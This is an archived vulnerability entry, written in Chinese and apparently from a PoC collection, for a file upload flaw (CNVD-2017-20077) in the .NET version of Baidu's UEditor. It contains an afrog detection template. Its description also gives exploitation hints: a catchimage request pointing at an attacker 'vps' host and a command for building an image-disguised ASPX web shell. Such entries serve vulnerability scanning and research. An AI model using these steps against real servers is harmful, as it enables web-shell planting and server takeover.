---
title: 'CNVD-2017-20077: Ueditor编辑器.net版本存在文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: baidu
product: Ueditor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2017/CNVD-2017-20077.yaml
biupoc_url: https://poc.biu.life/ti/vK-6fLU-NTwEF9PiejiyleX9iCOr4EVt8LbjZisnQJrEjT8RpdUxfj0xWWcUB9n6cfuyWBOLZM472JHzF9Io0ny-0VsSO2UOwxsa0ig7tdIijNHC6Pf7Um22StqWSQ
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-20077
- http://myblog.ac.cn/archives/cnvd-2017-20077%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
- https://www.cnblogs.com/zhibing/p/17074770.html
- https://avd.aliyun.com/detail?id=AVD-2021-909975
- https://github.com/ffffffff0x/1earn/blob/master/1earn/Security/RedTeam/Web%E5%AE%89%E5%85%A8/BS-Exploits.md
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1691&id=1520
---

# CNVD-2017-20077: Ueditor编辑器.net版本存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vK-6fLU-NTwEF9PiejiyleX9iCOr4EVt8LbjZisnQJrEjT8RpdUxfj0xWWcUB9n6cfuyWBOLZM472JHzF9Io0ny-0VsSO2UOwxsa0ig7tdIijNHC6Pf7Um22StqWSQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ueditor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

<form action="http://8.8.8.8:8001/ueditor/net/controller.ashx?action=catchimage" enctype="multipart/form-data" method="POST">http://vps/11.jpg?.aspx 11.jpg是图片马；制作图片马：copy 1.jpg/b +2.aspx 3.aspx

## PoC

```yaml
id: CNVD-2017-20077

info:
  name: Ueditor编辑器.net版本存在文件上传漏洞
  author: zan8in wuhua
  severity: critical
  verified: true
  description: |
    <form action="http://8.8.8.8:8001/ueditor/net/controller.ashx?action=catchimage" enctype="multipart/form-data" method="POST">
    http://vps/11.jpg?.aspx 11.jpg是图片马；制作图片马：copy 1.jpg/b +2.aspx 3.aspx
  reference:
    - https://www.CNVD.org.cn/flaw/show/CNVD-2017-20077
    - https://zhuanlan.zhihu.com/p/85265552
    - https://www.freebuf.com/vuls/181814.html
  tags: ueditor,cnvd,cnvd2017,fileupload
  created: 2020/09/11

rules:
  r0:
    request:
      method: GET
      path: /ueditor/net/controller.ashx?action=catchimage&encode=utf-8
      headers:
        Accept-Encoding: "deflate"
    expression: |
      response.status == 200 && response.body.bcontains(bytes(string("没有指定抓取源")))
  r1:
    request:
      method: GET
      path: /js/ueditor/net/controller.ashx?action=catchimage&encode=utf-8
      headers:
        Accept-Encoding: "deflate"
    expression: |
      response.status == 200 && response.body.bcontains(bytes(string("没有指定抓取源")))
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_cnvd-2017-20077-ueditor编辑器-net版本存在文件上传漏洞.yaml`](../../pocs/2025/2025_cnvd-2017-20077-ueditor编辑器-net版本存在文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2017/CNVD-2017-20077.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-20077
- http://myblog.ac.cn/archives/cnvd-2017-20077%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
- https://www.cnblogs.com/zhibing/p/17074770.html
- https://avd.aliyun.com/detail?id=AVD-2021-909975
- https://github.com/ffffffff0x/1earn/blob/master/1earn/Security/RedTeam/Web%E5%AE%89%E5%85%A8/BS-Exploits.md
- https://www.dptech.com/index.php?m=content&c=index&a=show&catid=1691&id=1520
